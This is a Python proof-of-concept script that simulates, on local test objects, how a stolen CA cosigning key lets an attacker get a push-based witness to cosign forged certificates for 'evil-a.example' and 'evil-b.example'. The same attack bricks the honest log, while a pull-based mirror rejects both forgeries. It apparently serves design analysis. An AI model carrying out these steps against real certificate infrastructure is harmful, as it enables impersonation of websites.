#!/usr/bin/env python3
"""PoC 05: Stolen CA Key Against Push Witness vs Pull Mirror (Sec 5.2, 7.3, 7.5).

Attacker steals ONLY the CA cosigner private key (canonical CA log stays honest):
- (a) Push Witness Log 1 hijack: attacker pushes n -> n+1 to Witness, receives
  a valid cosigned standalone cert for `evil-a.example` (accepted by RP), AND
  permanently bricks honest CA's Log 1 at the Witness on the next honest batch.
- (b) Silent Spare Log 2 activation: under fixed `maxSerial` covering spare log
  numbers (e.g., logs 1..4), attacker activates Log 2 [0, 1) at Witness without
  touching Log 1 at all; RP accepts `evil-b.example` while Log 1 keeps working.
- Contrast: Pull-based Mirror pulls strictly from canonical CA log servers and
  configured active logs, REJECTING both (a) and (b).
"""

from __future__ import annotations

import sys

from der_x509 import LeafCertTemplate
from ed25519_pure import Ed25519KeyPair
from mtc09 import (
    CosignerKey,
    LocalCA,
    LocalPullMirror,
    LocalPushWitness,
    LocalRelyingParty,
    MerkleTree,
    MTCLogEntry,
    TrustAnchorID,
)


def run() -> dict:
    now = 1_796_000_000
    ca_id = TrustAnchorID.parse("32473.5")
    w_id = TrustAnchorID.parse("32473.501")
    m_id = TrustAnchorID.parse("32473.502")

    ca_kp = Ed25519KeyPair.deterministic("poc05-ca")
    w_kp = Ed25519KeyPair.deterministic("poc05-witness")
    m_kp = Ed25519KeyPair.deterministic("poc05-mirror")

    honest_ca = LocalCA(ca_id, ca_kp)
    w_key = CosignerKey(w_id, w_kp, role="witness")
    m_key = CosignerKey(m_id, m_kp, role="mirror")

    witness = LocalPushWitness(w_key, {ca_id.to_bytes(): ca_kp.public_key})
    # Mirror only pulls from canonical honest CA Log 1
    mirror = LocalPullMirror(
        m_key, canonical_sources={(ca_id.to_bytes(), 1): honest_ca.get_log(1)}
    )

    # Honest CA issues initial n=4 entries on Log 1 and syncs Witness & Mirror
    for i in range(4):
        tpl = LeafCertTemplate(
            ca_id.to_bytes(),
            Ed25519KeyPair.deterministic(f"poc05-init-{i}").public_key,
            [f"legit-{i}.example"],
            now - 60,
            now + 7 * 86400,
        )
        honest_ca.append_leaf_cert(tpl, log_number=1)
    log1 = honest_ca.get_log(1)
    cp_init = honest_ca.sign_checkpoint(now, log_number=1)
    ok, _, _ = witness.push_checkpoint(
        ca_id, 1, 4, cp_init.root_hash, [], cp_init.ca_signature, now, now
    )
    assert ok
    ok, _, _ = mirror.sync_and_cosign_subtree(ca_id, 1, 0, 4, cp_init.root_hash)
    assert ok

    # RP trusts CA + Witness (maxSerial permits logs 1..4 per Section 7.5)
    rp_witness = LocalRelyingParty(
        ca_id,
        ca_kp.public_key,
        {w_key.id_bytes: (w_id, w_key.public_key)},
        quorum_threshold=1,
        min_serial=1 << 48,
        max_serial=(5 << 48) - 1,
    )
    # RP trusting CA + Mirror
    rp_mirror = LocalRelyingParty(
        ca_id,
        ca_kp.public_key,
        {m_key.id_bytes: (m_id, m_key.public_key)},
        quorum_threshold=1,
        min_serial=1 << 48,
        max_serial=(5 << 48) - 1,
    )

    # --- Attack (a): Attacker with stolen CA key pushes 4 -> 5 to Push Witness ---
    stolen_ca_cosigner = CosignerKey(ca_id, ca_kp, role="ca")
    evil_a_tpl = LeafCertTemplate(
        ca_id.to_bytes(),
        Ed25519KeyPair.deterministic("poc05-evil-a").public_key,
        ["evil-a.example"],
        now - 60,
        now + 7 * 86400,
    )
    evil_a_entry = MTCLogEntry.tbs_cert_entry(
        evil_a_tpl.encode_tbs_log_entry_contents(honest_ca.hash_fn)
    ).encode()
    # Attacker only needs public Log 1 entries 0..3 to build consistent tree of size 5
    atk_tree1 = MerkleTree(list(log1.tree.entries))
    atk_tree1.append(evil_a_entry)
    atk_root5 = atk_tree1.root_hash(5)
    cproof_4_to_5 = atk_tree1.consistency_proof(5, 0, 4)
    atk_cp5_sig = stolen_ca_cosigner.sign_subtree(
        ca_id.log_id(1), 0, 5, atk_root5, timestamp=now + 1
    )
    ok_a_push, _, _ = witness.push_checkpoint(
        ca_id, 1, 5, atk_root5, cproof_4_to_5, atk_cp5_sig, now + 1, now + 1
    )
    assert ok_a_push
    st_a_hash = atk_tree1.subtree_hash(4, 5)
    st_a_cproof = atk_tree1.consistency_proof(5, 4, 5)
    ok_a_st, _, w_sig_a = witness.cosign_subtree(ca_id, 1, 4, 5, st_a_hash, st_a_cproof)
    assert ok_a_st and w_sig_a is not None
    ca_sig_a = stolen_ca_cosigner.sign_subtree(ca_id.log_id(1), 4, 5, st_a_hash, timestamp=0)

    # Build standalone cert for evil-a.example at Log 1 index 4
    from mtc09 import MTCProof

    cert_a_der = evil_a_tpl.encode_x509_certificate(
        (1 << 48) | 4,
        MTCProof.build(4, 5, [], [ca_sig_a, w_sig_a]).encode(),
    )
    res_a_rp = rp_witness.verify_certificate(cert_a_der, now=now + 2)
    assert res_a_rp.ok and res_a_rp.dns_names == ["evil-a.example"]

    # Honest CA now tries to append its real entry at index 4 and push 4 -> 5 to Witness -> BRICKED!
    honest_next_tpl = LeafCertTemplate(
        ca_id.to_bytes(),
        Ed25519KeyPair.deterministic("poc05-honest-4").public_key,
        ["honest-next.example"],
        now - 60,
        now + 7 * 86400,
    )
    honest_ca.append_leaf_cert(honest_next_tpl, log_number=1)
    cp_honest5 = honest_ca.sign_checkpoint(now + 5, log_number=1)
    honest_cproof = log1.tree.consistency_proof(5, 0, 5)
    ok_honest_push, brick_reason, _ = witness.push_checkpoint(
        ca_id, 1, 5, cp_honest5.root_hash, honest_cproof, cp_honest5.ca_signature, now + 5, now + 5
    )
    assert not ok_honest_push

    # Mirror REJECTS Attack (a) because canonical Log 1 contains honest-next.example, not evil-a.example
    ok_mirror_a, mirror_a_reason, _ = mirror.sync_and_cosign_subtree(
        ca_id, 1, 4, 5, st_a_hash
    )
    assert not ok_mirror_a

    # --- Attack (b): Attacker silently activates spare Log 2 [0, 1) without touching Log 1 ---
    evil_b_tpl = LeafCertTemplate(
        ca_id.to_bytes(),
        Ed25519KeyPair.deterministic("poc05-evil-b").public_key,
        ["evil-b.example"],
        now - 60,
        now + 7 * 86400,
    )
    evil_b_entry = MTCLogEntry.tbs_cert_entry(
        evil_b_tpl.encode_tbs_log_entry_contents(honest_ca.hash_fn)
    ).encode()
    atk_tree2 = MerkleTree([evil_b_entry])
    atk_root2 = atk_tree2.root_hash(1)
    atk_cp2_sig = stolen_ca_cosigner.sign_subtree(
        ca_id.log_id(2), 0, 1, atk_root2, timestamp=now + 10
    )
    ok_b_push, _, _ = witness.push_checkpoint(
        ca_id, 2, 1, atk_root2, [], atk_cp2_sig, now + 10, now + 10
    )
    assert ok_b_push
    ok_b_st, _, w_sig_b = witness.cosign_subtree(ca_id, 2, 0, 1, atk_root2, [])
    assert ok_b_st and w_sig_b is not None
    ca_sig_b = stolen_ca_cosigner.sign_subtree(ca_id.log_id(2), 0, 1, atk_root2, timestamp=0)
    cert_b_der = evil_b_tpl.encode_x509_certificate(
        (2 << 48) | 0,
        MTCProof.build(0, 1, [], [ca_sig_b, w_sig_b]).encode(),
    )
    res_b_rp = rp_witness.verify_certificate(cert_b_der, now=now + 11)
    assert res_b_rp.ok and res_b_rp.dns_names == ["evil-b.example"]

    # Mirror REJECTS Attack (b) because Log 2 is not configured as a canonical source
    ok_mirror_b, mirror_b_reason, _ = mirror.sync_and_cosign_subtree(
        ca_id, 2, 0, 1, atk_root2
    )
    assert not ok_mirror_b
    assert not rp_mirror.verify_certificate(cert_a_der, now=now + 2).ok
    assert not rp_mirror.verify_certificate(cert_b_der, now=now + 11).ok

    return {
        "poc": "PoC 05: Stolen CA Key (Push Witness vs Pull Mirror)",
        "attack_a_witness_cert_accepted": res_a_rp.ok,
        "attack_a_honest_log1_bricked": not ok_honest_push,
        "attack_a_brick_reason": brick_reason,
        "attack_b_spare_log2_cert_accepted": res_b_rp.ok,
        "mirror_rejects_attack_a": not ok_mirror_a,
        "mirror_a_reason": mirror_a_reason,
        "mirror_rejects_attack_b": not ok_mirror_b,
        "mirror_b_reason": mirror_b_reason,
    }


def main() -> int:
    res = run()
    print(f"[PASS] {res['poc']}")
    for k, v in res.items():
        if k != "poc":
            print(f"  {k}: {v}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
